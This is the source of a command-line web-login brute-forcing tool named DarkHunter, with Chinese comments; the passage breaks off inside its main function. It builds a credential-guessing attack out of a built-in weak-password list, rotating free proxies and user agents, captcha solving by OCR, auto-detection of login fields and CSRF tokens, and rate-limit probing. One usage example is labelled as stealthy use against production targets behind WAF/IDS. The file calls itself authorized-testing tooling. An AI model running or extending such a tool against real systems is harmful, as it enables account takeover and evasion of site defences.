#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File : web_brute.py
@Author : 星澄河阮 / @Time : 2026/6/25 (Round 1-6 调优 2026/6/28)
@脚本说明 :
Web 弱口令爆破工具(模块化,urllib3 单次发包 + UA 字典 + 89ip 代理池)
所有业务逻辑在 tools.web_utils / tools.web_client / tools.proxy_89ip,
本脚本仅负责 CLI + 主循环 + 结果落盘。

【特性】
- try_web_login 返回 LoginResult 4 态(SUCCESS/DENIED/UNREACHABLE/ERROR)
- 6 优先级命中判定(401/403/5xx/30x/status+body/else)
- delay 节流下放到 worker 入口(per-worker jitter),主循环不 sleep
- UNREACHABLE(网络错)不计入 error_count,只 ERROR 计入
- --max-errors 默认 100(与 mysql/redis_brute 对齐)
- --fetch-proxies N 从 89ip 实时拉代理入池,轮询 + 失败计数剔除
- --proxy-file proxies.txt 复用历史代理池
- sticky UA(整次扫描一个 UA):防 nginx limit_req 触发 connection reset
- 结果落盘 chmod 0600,密码 mask_credential 遮蔽

【典型使用】
  # 直连 + 内置 UA
  python web_brute.py -H 192.168.88.66 --port 8080 --path /login \\
      --user-field username --pass-field password \\
      --success-string "Welcome" --fail-string "Invalid" \\
      -U user.txt -PASS passwd.txt -t 10 --delay 0.1

  # 89ip 代理池 + 自定义 UA 字典
  python web_brute.py -H target.com --scheme https \\
      --fetch-proxies 20 -t 5 --delay 0.2 \\
      --ua-file "D:\\Tools\\渗透测试资产\\通用密码本\\常见协议服务密码\\HTTP\\useragent\\useragent.dict" \\
      --success-string "dashboard" --output found.txt
"""
from __future__ import annotations
import argparse
import ipaddress
import logging
import os
import random
import socket
import sys
import time
from concurrent.futures import ThreadPoolExecutor  # 仅 type hint 用
from functools import partial
from pathlib import Path

from tools.brute_runner import run_brute  # R1 通用主循环
from tools.dict_loader import PATH_USERAGENTS  # UA 字典路径常量(load_ua_pool 函数从 web_utils 走)
from tools.proxy_89ip import ProxyPool, fetch_proxies
from tools.redis_brute_io import load_passwords
from tools.net_utils import precheck_port  # L1:统一下沉
from tools.result_writer import mask_credential, save_result
from setting.color import env_disables_color, cprint  # codereview M1+M3: 走 baseline 统一接口 + GBK-safe print
from tools.web_utils import (
    DEFAULT_UA_POOL,
    LoginStatus,
    load_ua_pool,
    try_web_login,
    validate_proxy,
)

# L3:日志配置走顶层入口(dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger
configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100  # 与 mysql/redis_brute 对齐

# === Round 1:字典优先级提到模块级,覆盖实战高频弱口令 ===
# 参考 mysql_brute.PRIORITY_USERS / PRIORITY_PASSES 实战高频弱口令覆盖思路 (mysql Round 1)
# 加 5 条实战高频 (admin123 / 12345678 / P@ssw0rd / qwe123 / 123qwe), 覆盖
# woniusales 类 PHP CMS 常见弱口令。空密码排第 1: 部分 PHP 应用管理员忘设密码场景。
WEB_PRIORITY_USERS = [
    "admin",          # Top 1, 几乎所有 CMS / 后台默认
    "root",           # 通用 root, 少数 web 应用允许
    "administrator",  # Windows IIS / 部分企业后台
    "user",           # 测试环境默认
    "test",           # 测试环境
    "guest",          # 公共账号
    "manager",        # 部分管理后台
    "www",            # 老旧 PHP 应用 (Apache 默认账号)
]
WEB_PRIORITY_PASSES = [
    "",               # 空密码, PHP 应用常见忘记设密码
    "admin",          # Top 弱口令,与 username 同名
    "root",           # 通用 root
    "123456",         # Top 弱口令
    "password",       # 英文 password 通用占位
    "admin123",       # admin 类高频, 与 username 拼接
    "12345678",       # 8 位数字 Top
    "P@ssw0rd",       # 复杂度要求下的常见弱口令
    "qwe123",         # 键盘序列
    "123qwe",         # 键盘序列反向
    "test",           # 测试环境
    "guest",          # guest 默认密码
]


# === Round 6:WAF/Rate-limit 探测 ===
# web 与 mysql/redis 不同 — WAF 在 HTTP 层 (CloudFlare/AWS WAF), 不在 TCP 层
# 因此 socket_split 不适用; 改用 HTTP 速率探测 (5 请求内 429 → 自动调高 --delay)
RATE_LIMIT_PROBE_COUNT = 5
RATE_LIMIT_DEFAULT_DELAY = 1.0   # 探测到 429 后建议的 delay


# === Round 5: CLI 4 件套 helper (与 mysql/ssh/redis_brute 完全对齐) ===
def _ensure_stderr_handler() -> None:
    """idempotent basicConfig — 直接运行 + dispatch 模式都不挂重复 handler

    与 mysql/ssh/redis_brute 同款: Python `logging.basicConfig` 在无 force 参数时只生效一次,
    但 dispatch 模式下 darkhunter 顶层入口可能先挂过 handler; 这里再加一次是安全的
    (StreamHandler 数量检查)。

    Round 5 增强: PowerShell 默认 codepage 是 GBK (Windows 11 CN), 含中文 / Unicode
    replacement char 的日志会触发 UnicodeEncodeError。强制把 sys.stderr 切到 UTF-8。
    """
    # Round 5 增强: 强制 stderr + stdout 都用 UTF-8 (防 GBK 下中文/Unicode replacement char 报错)
    # 1) 设环境变量 (影响 subprocess + 新 Python 流)
    os.environ.setdefault("PYTHONIOENCODING", "utf-8")
    # 2) 重新配置已存在的 stderr/stdout (PowerShell 默认 codepage = GBK)
    for stream in (sys.stderr, sys.stdout):
        try:
            if hasattr(stream, "reconfigure"):
                stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception as e:
            logger.debug(f"stream reconfigure utf-8 failed (codepage stays default): {type(e).__name__}: {e}")
    root = logging.getLogger()
    if not any(isinstance(h, logging.StreamHandler) and getattr(h, 'stream', None) is sys.stderr
               for h in root.handlers):
        logging.basicConfig(
            level=logging.INFO,
            format="%(message)s",
            stream=sys.stderr,
        )


def _set_log_level(args) -> None:
    """按 --verbose / --quiet / 默认 三档调 root logger level

    与 mysql/ssh/redis_brute 完全对齐:
    - 默认 (无 -v, 无 --quiet): WARNING (只显示命中 + WARNING/ERROR)
    - --verbose: INFO (显示进度日志 + ETA)
    - --quiet: CRITICAL (logging.disable, 完全静音)
    """
    if getattr(args, "quiet", False):
        logging.disable(logging.CRITICAL)
    elif getattr(args, "verbose", False):
        logging.getLogger().setLevel(logging.INFO)
    else:
        logging.getLogger().setLevel(logging.WARNING)


def _resolve_port(args) -> int:
    """port=0 时按 scheme 自动推断(http→80, https→443)"""
    if args.port and args.port > 0:
        return args.port
    if args.scheme == "https":
        return 443
    return 80


def _resolve_scheme(args) -> str:
    """scheme 没显式给时按端口推断(443→https, 其它→http)"""
    if args.scheme:
        return args.scheme
    if args.port == 443:
        return "https"
    return "http"


def _warn_internal_target(host: str) -> None:
    """内网/loopback IP 警告一次(不退出,用户可能合法自测内网)"""
    try:
        ip = ipaddress.ip_address(host)
        if ip.is_private or ip.is_loopback or ip.is_link_local:
            logger.warning(f"目标 {host} 为内网/loopback,确认授权范围后再继续")
    except ValueError:
        # 不是 IP(域名),跳过
        pass


# === Round 6:WAF/Rate-limit 探测 (web 与 mysql/redis 不同 — HTTP 层) ===
def _probe_rate_limit(
    host: str,
    port: int,
    scheme: str,
    path: str,
    timeout: int = 5,
    *,
    user_agent: Optional[str] = None,
    proxy: Optional[str] = None,
    verify_ssl: bool = True,
) -> tuple[bool, str]:
    """主动探测目标是否启用 rate limit (HTTP 429) / WAF (HTTP 403/503 等)。

    流程:
    1) 发 RATE_LIMIT_PROBE_COUNT 个 OPTIONS 探测 (副作用最小, 不改服务端状态)
    2) 任何 1 个 429 → True (触发 rate limit, 建议加大 --delay)
    3) 全部 2xx → False (无 rate limit)
    4) 异常/超时 → False (无法判定, 不阻塞用户)

    :return: (rate_limited, reason)
    """
    from tools.web_client import web_request
    url = f"{scheme}://{host}:{port}{path}"
    # Round 6 修正: 探测用 ASCII 安全 UA (避免 useragents.dict 含高字节触发 latin-1 encode 错)
    # 与随机 sticky UA 无关, 只为探测用
    headers = {"User-Agent": "Mozilla/5.0 (compatible; DarkHunter/1.0 RateLimitProbe)"}
    rate_limited_count = 0
    error_count = 0
    ok_count = 0
    for _ in range(RATE_LIMIT_PROBE_COUNT):
        try:
            status, _, _, _ = web_request(
                method="OPTIONS", url=url, headers=headers,
                timeout=min(timeout, 3), proxy=proxy,
                verify_ssl=verify_ssl, follow_redirects=False,
            )
            if status == 429:
                rate_limited_count += 1
            elif 200 <= status < 400:
                ok_count += 1
            else:
                error_count += 1
        except (OSError, ValueError, RuntimeError) as e:
            error_count += 1
            logger.debug(f"rate-limit probe error: {type(e).__name__}: {e}")
    if rate_limited_count > 0:
        return True, (f"探测 {RATE_LIMIT_PROBE_COUNT} 次 OPTIONS, "
                     f"{rate_limited_count} 次 HTTP 429 (rate limit 触发, 建议加大 --delay)")
    if error_count >= RATE_LIMIT_PROBE_COUNT:
        return False, f"探测 {RATE_LIMIT_PROBE_COUNT} 次 OPTIONS, 全部非 2xx (无法判定 rate limit)"
    return False, f"探测 {RATE_LIMIT_PROBE_COUNT} 次 OPTIONS ({ok_count} 次 2xx, {error_count} 次非 2xx), 无 rate limit 触发"


def _resolve_delay(
    args_delay: float,
    host: str,
    port: int,
    scheme: str,
    path: str,
    timeout: int,
    *,
    user_agent: Optional[str] = None,
    proxy: Optional[str] = None,
    verify_ssl: bool = True,
    skip_probe: bool = False,
) -> float:
    """根据探测结果动态决定 --delay

    Round 6: web 与 mysql/redis 不同 — WAF 在 HTTP 层 (CloudFlare/AWS WAF),
    socket_split 不适用。改为探测 rate limit (HTTP 429) 后动态调高 --delay。

    优先级:
    1. 用户显式传 --delay > 0 → 用用户的 (opt-in, 用户已明确)
    2. --probe-rate-limit 未传 → 跳过探测, 用 delay=0 (默认快速, 与 mysql_brute 不冲突)
    3. 探测到 rate limit → 用 RATE_LIMIT_DEFAULT_DELAY (1.0s, 防 ban)
    4. 探测无 rate limit → 用 delay=0 (快速爆破)

    默认 opt-out 是因为: web_brute 的目标是登录端点, 通常已知是否受 WAF 保护,
    而 mysql/redis 是扫描场景默认 auto。web_brute 让用户显式 opt-in。
    """
    if args_delay > 0:
        # 用户显式传 → 优先用户值
        return args_delay
    if skip_probe:
        # 显式 opt-in 跳过探测 (默认行为)
        return 0
    try:
        rate_limited, reason = _probe_rate_limit(
            host, port, scheme, path, timeout=timeout,
            user_agent=user_agent, proxy=proxy, verify_ssl=verify_ssl,
        )
        if rate_limited:
            logger.warning(f"[!] rate limit 探测: {reason}, 自动设 --delay={RATE_LIMIT_DEFAULT_DELAY}s")
            return RATE_LIMIT_DEFAULT_DELAY
        else:
            logger.info(f"[*] rate limit 探测: {reason}, --delay 保持 0")
            return 0
    except (OSError, ValueError, RuntimeError) as e:
        logger.debug(f"rate limit 探测失败: {type(e).__name__}: {e}, --delay 保持 0")
        return 0


def build_parser() -> argparse.ArgumentParser:
    """构建 argparse parser (供 darkhunter dispatcher 复用, --help 自动彩色渲染)."""
    p = argparse.ArgumentParser(
        description="Web 弱口令爆破工具 (urllib3 + UA 字典 + 89ip 代理池,仅限授权测试)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""典型使用示例:
  1) 直连基线 (推荐新目标,内网测试)
     python web_brute.py -H 192.168.88.66 --port 8080 \\
         --path /woniusales/user/login --user-field username --pass-field password \\
         --vcode-field verifycode --vcode-url /woniusales/vcode \\
         --success-string "login-pass" --fail-string "login-fail" \\
         -U user.txt -PASS web_passwd.txt -t 5
  2) 内网高速 (无 WAF, 验证码简单)
     python web_brute.py -H 192.168.88.66 -t 20 --delay 0 -U user.txt -PASS web_passwd.txt
  3) 生产隐蔽 (WAF/IDS 前, 慢速防封)
     python web_brute.py -H target.com --scheme https -t 5 --delay 0.2 \\
         --fetch-proxies 20 -U user.txt -PASS web_passwd.txt
  4) 验证码场景 (ddddocr 反复重试)
     python web_brute.py -H 192.168.88.66 --port 8080 \\
         --path /login --vcode-url /vcode --vcode-field verifycode \\
         --vcode-retry 3 --vcode-length 4 \\
         --success-string "success" -U user.txt -PASS passwd.txt

参数 --no-color 禁用 ANSI 颜色 (stdout 重定向到文件时用)。
参数 --no-ssl-verify 关闭 HTTPS 证书校验 (自签证书 / 测试环境)。
参数 --vcode-retry N 每次 (user, pwd) 总尝试次数 (1 = 不重试; ddddocr 准度低场景 3-5)。
参数 --vcode-length N 验证码期望长度 (短于 N 视为识别失败触发 retry, 长于 N 截前 N 位)。
参数 -v / --verbose 显示 INFO 进度日志 (含 ETA), --quiet 完全静音。
参数 --dry-run-exploit 命中后仅打印结果, 不进入交互 (CI/批处理场景)。""",
    )
    p.add_argument("-H", "--host", required=True, help="目标主机 (IP 或域名)")
    p.add_argument("--port", type=int, default=0,
                   help="目标端口 (默认 0:按 --scheme 自动 http→80 https→443)")
    p.add_argument("--scheme", choices=["http", "https"], default=None,
                   help="URL scheme (默认按端口推断)")
    # 这 5 个 default 改 argparse.SUPPRESS,用于区分"用户没传"vs"用户传了默认值",
    # 配合 --auto-detect 时 detect 结果可补缺,用户显式传值仍优先
    p.add_argument("--method", default=argparse.SUPPRESS,
                   choices=["GET", "POST", "PUT", "HEAD", "PATCH", "DELETE", "OPTIONS"],
                   help="HTTP 方法 (默认 POST)")
    p.add_argument("--path", default="/", help="请求路径 (默认 /,必须以 / 开头)")
    p.add_argument("--user-field", default=argparse.SUPPRESS, help="用户名字段名 (默认 username)")
    p.add_argument("--pass-field", default=argparse.SUPPRESS, help="密码字段名 (默认 password)")
    p.add_argument("--body-format", default=argparse.SUPPRESS,
                   choices=["form", "json", "raw"],
                   help="请求体格式 (默认 form)")
    p.add_argument("--body-template", default=None,
                   help="raw 模式模板,含 %%U%%%%P%% 占位符,例: '{\"u\":\"%%U%%\",\"p\":\"%%P%%\"}'")
    p.add_argument("--success-string", default=None,
                   help="命中判定子串(响应 body 含此串视为成功)")
    p.add_argument("--fail-string", default=None,
                   help="防 false-positive:响应 body 含此串视为失败(优先级高于 success-string)")
    p.add_argument("--success-status", type=int, default=200,
                   help="命中判定状态码(默认 200,与 success-string 同时使用时是 AND)")
    p.add_argument("--success-redirect", action="store_true",
                   help="30x 跳转到非登录页视为成功(默认 deny by default; "
                        "隐式启用 --no-follow-redirect, 否则 urllib3 自动跟 30x 拿不到状态码)")
    p.add_argument("-U", "--users", default="user.txt", help="用户名字典文件 (默认 user.txt)")
    p.add_argument("-PASS", "--passwords", default="passwd.txt", help="密码字典文件 (默认 passwd.txt)")
    p.add_argument("--ua-file", default=None,
                   help="UA 字典文件路径(默认 None 用内置 ~20 条)")
    p.add_argument("--vcode-url", default=None,
                   help="验证码图片 URL(相对/绝对均可);每 user/pwd 组合都 GET 新图+OCR+塞 body")
    p.add_argument("--vcode-field", default=argparse.SUPPRESS,
                   help="验证码字段名 (默认 verifycode,对应 woniusales 等)")
    p.add_argument("--auto-detect", action="store_true",
                   help="开启后自动 GET 登录页识别 method/format/字段名/CSRF/vcode/密码变换")
    p.add_argument("--get-path", default=None,
                   help="detect 阶段 GET 的登录页路径(默认 = --path,登录页/POST端点分开的场景用)")
    p.add_argument("--password-transform", default=None,
                   choices=[None, "md5", "sha1", "sha256", "base64"],
                   help="密码预处理(JS 端常见:md5/base64)。auto-detect 可自动识别,本参数手动覆盖")
    p.add_argument("--vcode-retry", type=int, default=1,
                   help="vcode 分支每次 (user, pwd) 总尝试次数(默认 1 不重试;"
                        " 配 ddddocr 准度低场景 3-5)"
                        " 每次失败会重新 GET 新图+OCR+POST,直到 SUCCESS/UNREACHABLE/ERROR/用完")
    p.add_argument("--vcode-model", default="standard",
                   choices=["standard", "beta"],
                   help="ddddocr 模型(默认 standard;部分大小写混合码 beta 略准)")
    p.add_argument("--vcode-length", type=int, default=None,
                   help="验证码期望长度(整数,默认 None 不裁剪);"
                        " 启用后:识别短于期望 → 视为失败触发 retry,长于期望 → 截前 N 位")
    p.add_argument("--fetch-proxies", type=int, default=0,
                   help="从 89ip 拉 N 条代理入池 (默认 0 不拉)")
    p.add_argument("--proxy-required", action="store_true",
                   help="强制要求代理(89ip 拉空 / proxy-file 为空时 sys.exit 报错,默认静默退化为直连 — S2)")
    p.add_argument("--max-proxy-file-size", type=int, default=10 * 1024 * 1024,
                   help="proxy-file 大小上限(默认 10MB,防恶意大文件 OOM — S8)")
    p.add_argument("--proxy-file", default=None,
                   help="代理池文件(每行 http://ip:port,优先级高于 --fetch-proxies)")
    p.add_argument("--no-ssl-verify", action="store_true", help="关闭 SSL 证书校验")
    p.add_argument("--no-follow-redirect", action="store_true",
                   help="不跟随 30x 重定向 (默认跟随)")
    p.add_argument("-t", "--threads", type=int, default=10, help="并发线程数 (默认 10)")
    p.add_argument("--timeout", type=int, default=5, help="请求超时秒数 (默认 5)")
    p.add_argument("--delay", type=float, default=0,
                   help="每次尝试间隔秒数(默认 0,推荐 0.1 防封)")
    p.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                   help=f"连续协议错误上限(默认 {MAX_ERRORS_DEFAULT})")
    p.add_argument("--output", help="保存发现的弱口令到文件 (权限 0600,密码自动遮蔽)")
    # === Round 5: 4 件套 (-v / --quiet / --no-color / --dry-run-exploit) ===
    p.add_argument("-v", "--verbose", action="store_true",
                   help="显示 INFO 进度日志 (含 ETA, 默认隐藏)")
    p.add_argument("--quiet", action="store_true",
                   help="完全静音 (logging.disable CRITICAL, --help / 命中仍输出)")
    p.add_argument("--no-color", action="store_true",
                   help="关闭 ANSI 颜色 (也可通过 NO_COLOR=1 环境变量)")
    p.add_argument("--dry-run-exploit", action="store_true",
                   help="命中后仅打印结果, 不进入交互 (CI/批处理场景; web 无文件利用, 仅打印 hit)")
    # === Round 6: WAF/rate-limit 探测 opt-in (默认关闭, 与 mysql_brute 默认 auto 不同) ===
    # web_brute 默认关闭: 登录端点通常已知是否受 WAF 保护, 默认探测会增加 5 次请求 + 引入编码错风险
    # 用户显式 opt-in: --probe-rate-limit → 探测 rate limit, 命中 429 自动设 --delay=1.0
    p.add_argument("--probe-rate-limit", action="store_true",
                   help="启用 rate limit 探测 (Round 6, 默认关闭; 启用后 OPTIONS 探测 5 次, "
                        "命中 HTTP 429 自动设 --delay=1.0s 防 ban)")
    p.add_argument("--report", choices=["html", "json", "md"], default=None,
                   help="扫描后自动生成报告 (html/json/md, 默认不生成, 保持向后兼容)")
    return p


def _validate_args(args) -> tuple[str, int]:
    """main() 入 scan_target 前全校验 (Round 2: 全部失败 sys.exit(2))。

    失败即参数错,与 mysql/ssh/redis_brute 退出码契约完全对齐。
    返回 (scheme, port)。
    """
    # 字典文件 (Round 2: 参数错 → exit 2, 与 scan-* / mysql/ssh/redis 完全对齐)
    if not Path(args.users).is_file():
        logger.error(f"用户字典不存在: {args.users}")
        sys.exit(2)
    if not Path(args.passwords).is_file():
        logger.error(f"密码字典不存在: {args.passwords}")
        sys.exit(2)
    # proxy 文件(设了就要存在)
    if args.proxy_file and not Path(args.proxy_file).is_file():
        logger.error(f"代理池文件不存在: {args.proxy_file}")
        sys.exit(2)
    # 命中判定二选一必填
    if not args.success_string and args.success_status == 0:
        logger.error("必须传 --success-string 或 --success-status (默认 200,如需改请显式传)")
        sys.exit(2)
    # --success-status 范围校验 (100-599 是合法 HTTP status code, 0 已在上一步拦截)
    if not args.success_string and not (100 <= args.success_status <= 599):
        logger.error(f"--success-status 必须在 100-599 范围, 实际 {args.success_status}")
        sys.exit(2)
    # path 必须 / 开头且不含 ://(防 SSRF/open-redirect 滥用)
    if not args.path.startswith("/"):
        logger.error(f"--path 必须以 / 开头: {args.path}")
        sys.exit(2)
    if "://" in args.path:
        logger.error(f"--path 含 ://(疑似 SSRF): {args.path}")
        sys.exit(2)
    # vcode-url 同上(相对路径以 / 开头,绝对 URL 不强校验)
    if args.vcode_url:
        if not (args.vcode_url.startswith("/") or args.vcode_url.startswith(("http://", "https://"))):
            logger.error(f"--vcode-url 必须以 / 开头(相对路径)或 http(s)://(绝对): {args.vcode_url}")
            sys.exit(2)
        if args.vcode_url.startswith("/") and "://" in args.vcode_url:
            logger.error(f"--vcode-url 相对路径含 ://: {args.vcode_url}")
            sys.exit(2)
    # get-path(仅 --auto-detect 用)同 path 校验
    if args.get_path:
        if not (args.get_path.startswith("/") or args.get_path.startswith(("http://", "https://"))):
            logger.error(f"--get-path 必须以 / 开头(相对路径)或 http(s)://(绝对): {args.get_path}")
            sys.exit(2)
        if args.get_path.startswith("/") and "://" in args.get_path:
            logger.error(f"--get-path 相对路径含 ://: {args.get_path}")
            sys.exit(2)
    # raw 模式必传 template 且含占位符(SUPPRESS → getattr 兜底)
    body_format = getattr(args, "body_format", "form")
    if body_format == "raw":
        if not args.body_template or "%U%" not in args.body_template or "%P%" not in args.body_template:
            logger.error("--body-format=raw 必须传 --body-template 且含 %U% 和 %P%")
            sys.exit(2)
    # port 范围
    if args.port and not (1 <= args.port <= 65535):
        logger.error(f"--port 非法(必须 1-65535 或 0 自动): {args.port}")
        sys.exit(2)

    # === Round 2: 新增 runtime 参数校验 (与 redis_brute.R2 _validate_runtime_args 对齐) ===
    if args.threads < 1:
        logger.error(f"--threads 必须 ≥ 1, 实际 {args.threads}")
        sys.exit(2)
    if args.timeout <= 0:
        logger.error(f"--timeout 必须 > 0, 实际 {args.timeout}")
        sys.exit(2)
    if args.delay < 0:
        logger.error(f"--delay 必须 ≥ 0, 实际 {args.delay}")
        sys.exit(2)
    if args.max_errors < 1:
        logger.error(f"--max-errors 必须 ≥ 1, 实际 {args.max_errors}")
        sys.exit(2)
    # --vcode-retry 必须 ≥ 1 (Round 4 配套)
    if getattr(args, "vcode_retry", 1) < 1:
        logger.error(f"--vcode-retry 必须 ≥ 1, 实际 {args.vcode_retry}")
        sys.exit(2)
    # --vcode-length 必须 ≥ 1 (Round 4 配套)
    if getattr(args, "vcode_length", None) is not None and args.vcode_length < 1:
        logger.error(f"--vcode-length 必须 ≥ 1, 实际 {args.vcode_length}")
        sys.exit(2)
    # --fetch-proxies 必须 ≥ 0
    if args.fetch_proxies < 0:
        logger.error(f"--fetch-proxies 必须 ≥ 0, 实际 {args.fetch_proxies}")
        sys.exit(2)
    # --max-proxy-file-size 必须 ≥ 0
    if args.max_proxy_file_size < 0:
        logger.error(f"--max-proxy-file-size 必须 ≥ 0, 实际 {args.max_proxy_file_size}")
        sys.exit(2)

    # === Round 2: --output 父目录 pre-check (与 redis_brute._validate_output_path 对齐) ===
    if args.output:
        parent = Path(args.output).parent
        # parent == "" 表示当前目录, 永远存在
        if str(parent) and not parent.is_dir():
            logger.error(f"--output 父目录不存在: {parent}")
            sys.exit(2)

    # === H4 修复:--success-redirect 隐式启用 --no-follow-redirect ===
    # 之前需要用户同时传 --success-redirect --no-follow-redirect 才能拿到 30x 状态码,
    # 默认 follow_redirects=True 时 urllib3 自动跟 30x → 200,跳到 success_status 分支,
    # Spring Security / Django / Flask 表单 POST 凭据 → 302→/dashboard 这类目标全漏报。
    # 现在 --success-redirect 单开即可, validate_args 隐式把 follow_redirects 关掉。
    if getattr(args, 'success_redirect', None) and not getattr(args, 'no_follow_redirect', None):
        logger.info("--success-redirect 已隐式启用 --no-follow-redirect "
                    "(需要 30x 状态码判定命中,否则 urllib3 会自动跟到 200)")
        args.no_follow_redirect = True  # 隐式开 → main() 里 follow_redirects = not args.no_follow_redirect → False

    scheme = _resolve_scheme(args)
    port = _resolve_port(args)
    if not (1 <= port <= 65535):
        logger.error(f"端口解析非法: {port}")
        sys.exit(2)
    return scheme, port


# === auto-detect 合并辅助 ===
def _resolve_arg(args, name: str, default):
    """用户没传(SUPPRESS 缺失)→ default;传了 → 用用户的值。

    argparse.SUPPRESS 让 hasattr(args, name) 返 False,据此区分
    "用户没传"vs"用户传了 arg 默认值"。
    """
    return getattr(args, name, default) if hasattr(args, name) else default


def _merge_detect_config(args, cfg) -> dict:
    """用户显式传(SUPPRESS 缺失 / CLI 显式传) > detect 结果(cfg.xxx) > default。

    返回 dict 供 main() 解包后透传到 scan_target。
    csrf_field/csrf_value 暂不暴露 CLI,直接用 detect 结果。
    password_transform 用 argparse default=None 区分(None = 未传,用 detect 结果)。
    """
    return {
        "method":              _resolve_arg(args, "method", cfg.method),
        "user_field":          _resolve_arg(args, "user_field", cfg.user_field),
        "pass_field":          _resolve_arg(args, "pass_field", cfg.pass_field),
        "body_format":         _resolve_arg(args, "body_format", cfg.body_format),
        "vcode_field":         _resolve_arg(args, "vcode_field", cfg.vcode_field),
        "csrf_field":          cfg.csrf_field,
        "csrf_value":          cfg.csrf_value,
        "password_transform":  (
            args.password_transform
            if getattr(args, "password_transform", None) is not None
            else cfg.password_transform
        ),
    }


def scan_target(
    host: str,
    port: int,
    scheme: str,
    users: list[str],
    passwords: list[str],
    *,
    method: str,
    path: str,
    user_field: str,
    pass_field: str,
    body_format: str,
    body_template: Optional[str],
    success_string: Optional[str],
    fail_string: Optional[str],
    success_status: int,
    success_redirect: bool,
    threads: int,
    timeout: int,
    delay: float,
    max_errors: int,
    proxy_pool: Optional[ProxyPool],
    verify_ssl: bool,
    follow_redirects: bool,
    ua: str,
    vcode_url: Optional[str],
    vcode_field: str,
    csrf_field: Optional[str] = None,
    csrf_value: Optional[str] = None,
    password_transform: Optional[str] = None,
    vcode_retry: int = 1,
    vcode_model: str = "standard",
    vcode_length: Optional[int] = None,
) -> list[tuple[str, str]]:
    """多线程爆破,返回 [(user, password), ...](R1:走 run_brute 的 submit_fn 模式)

    web 路径特殊:每个 task 前要从代理池 acquire 一个代理,bound 接受 proxy=... kwarg,
    所以用 submit_fn 模式让 caller 自己构造 future_to_task,run_brute 只负责 as_completed 消费。
    """
    # 端口预检(http 场景 TCP 通就大概率有 Web;不是 100% 保证,失败也不中断)
    if not precheck_port(host, port, timeout=min(timeout, 2)):
        logger.error(f"[-] {host}:{port} 端口不可达或未开放")
        return []

    # 常见弱口令优先 (对齐 mysql/redis_brute, Round 1: 模块级常量)
    ordered_users = WEB_PRIORITY_USERS + [u for u in users if u not in WEB_PRIORITY_USERS]
    ordered_passes = WEB_PRIORITY_PASSES + [p for p in passwords if p not in WEB_PRIORITY_PASSES]

    tasks = [(user, pwd) for user in ordered_users for pwd in ordered_passes]
    logger.info(
        f"开始爆破 {scheme}://{host}:{port}{path} "
        f"用户:{len(ordered_users)} 密码:{len(ordered_passes)} "
        f"线程:{threads} UA:{'sticky(' + ua[:30] + '...)' if ua else '无'} "
        f"代理:{len(proxy_pool) if proxy_pool else '直连'} "
        f"验证码:{('ON(' + vcode_url + ')' if vcode_url else 'OFF')}"
    )

    # 用 partial 注入不变的 kwargs(每个 task 单独 partial 才能绑不同的 proxy)
    base_partial = partial(
        try_web_login,
        host=host, port=port, scheme=scheme, method=method, path=path,
        user_field=user_field, pass_field=pass_field,
        body_format=body_format, body_template=body_template,
        success_string=success_string, fail_string=fail_string,
        success_status=success_status, success_redirect=success_redirect,
        timeout=timeout, delay=delay,
        verify_ssl=verify_ssl, follow_redirects=follow_redirects,
        ua=ua, vcode_url=vcode_url, vcode_field=vcode_field,
        csrf_field=csrf_field, csrf_value=csrf_value,
        password_transform=password_transform,
        vcode_retry=vcode_retry, vcode_model=vcode_model, vcode_length=vcode_length,
    )

    def _submit(executor):
        """submit_fn:每个 task 单独 partial 绑 proxy,然后 submit"""
        f2t = {}
        for user, pwd in tasks:
            proxy = proxy_pool.acquire() if proxy_pool is not None else None
            # per-task partial:绑 proxy 到 bound
            bound = partial(base_partial, proxy=proxy) if proxy else base_partial
            future = executor.submit(bound, user=user, password=pwd)
            f2t[future] = (user, pwd, proxy)
        return f2t

    def _on_result(task, result):
        """on_result 回调:代理 mark_fail/mark_success"""
        user, pwd, proxy_used = task
        if proxy_used and proxy_pool is not None:
            if result.status is LoginStatus.UNREACHABLE:
                proxy_pool.mark_fail(proxy_used)
            elif result.status in (LoginStatus.SUCCESS, LoginStatus.DENIED):
                proxy_pool.mark_success(proxy_used)

    def _extra_log(completed, total, found, error_count, elapsed):
        """progress_extra_log:在进度日志末尾拼 '代理存活:X 剔除:Y' (M2)"""
        if proxy_pool is not None:
            return f"  代理存活:{proxy_pool.alive_count}  剔除:{proxy_pool.dead_count}"
        return ""

    ret = run_brute(
        submit_fn=_submit,
        threads=threads, max_errors=max_errors,
        host_port_label=f"{scheme}://{host}:{port}{path}",
        on_result=_on_result,
        progress_extra_log=_extra_log,
    )

    # 代理池耗尽提示(主循环结束后)
    if proxy_pool is not None and proxy_pool.alive_count == 0 and not ret["found"]:
        logger.error(f"代理池全部 dead,无法继续")
    # found 元素是 (user, pwd, proxy),提取 (user, pwd)
    return [(t[0], t[1]) for t in ret["found"]]


def main():
    """CLI 入口:解析参数 → 校验 → 准备 UA/代理池 → 调 scan_target → 落盘.

    流程:build_parser → _validate_args(校验字典/代理/proxy/path/raw 等)→
    可选 --auto-detect(合并探测结果)→ 准备 sticky UA + 代理池(89ip 或 file)→
    scan_target 多线程爆破 → 命中且 --output 则 save_result (密码 mask_credential 遮蔽)。

    Round 5: 加 4 件套 (_ensure_stderr_handler / _set_log_level / --no-color / --dry-run-exploit)
    """
    # Round 5: idempotent basicConfig — 直接运行 + dispatch 模式都不挂重复 handler
    _ensure_stderr_handler()
    parser = build_parser()
    args = parser.parse_args()

    # Round 5: 日志级别 + 颜色控制 (早于 startup 校验, 让校验错误也走静音模式)
    _set_log_level(args)
    if args.no_color or env_disables_color():
        from setting.color import set_enabled
        set_enabled(False)

    scheme, port = _validate_args(args)
    _warn_internal_target(args.host)

    # L8:启动期预检 ddddocr(仅当用户传 --vcode-url 时)— 缺失直接 sys.exit(2),
    # 避免 web_utils 每次请求都 ImportError 计入 error_count
    if args.vcode_url:
        try:
            import ddddocr  # noqa: F401
        except ImportError:
            logger.error(f"--vcode-url 已传,但 ddddocr 未安装;pip install ddddocr 后重试")
            sys.exit(2)

    # === --auto-detect:探测登录页,合并到主循环参数 ===
    detected_cfg = None
    if args.auto_detect:
        from tools.web_autodetect import detect_login_config
        get_path = args.get_path or args.path
